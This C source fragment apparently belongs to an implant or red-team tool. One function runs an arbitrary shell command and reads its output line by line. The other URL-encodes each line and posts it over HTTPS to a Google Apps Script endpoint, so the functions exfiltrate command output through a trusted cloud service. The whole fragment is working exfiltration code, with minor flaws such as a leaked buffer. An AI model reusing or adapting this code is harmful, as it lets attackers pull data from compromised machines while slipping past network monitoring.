void exfilGScriptHelper(char *message, char *scriptToken){
    char *hostname = "script.google.com";
    char *portNumber = "443";
    char path[255] = {0};
    snprintf(path, sizeof(path), "macros/s/%s/dev", scriptToken);

    char *encoded = url_encode(message);
    char parameter[30000] = {0}; 
    snprintf(parameter, sizeof(parameter), "data=%s", encoded);

    // free(encoded); // TODO: Stop all memory leaks from encoded

    POST_HTTPS(hostname, portNumber, path, parameter);
}

void exfilGScriptComplete(char *command, char *scriptToken){
    FILE *fp;
    char buffer[30000] = {0};  

    fp = popen(command, "r");
    if (fp == NULL) {
        perror("popen failed");
        exit(EXIT_FAILURE);
    }

    // Case if the command output is too large
    while(fgets(buffer, sizeof(buffer), fp) != NULL) {
        // Remove newline character if present
        size_t len = strlen(buffer);
        if (len > 0 && buffer[len - 1] == '\n') {
            buffer[len - 1] = '\0';
        }
        exfilGScriptHelper(buffer, scriptToken);
    }

    fclose(fp);
}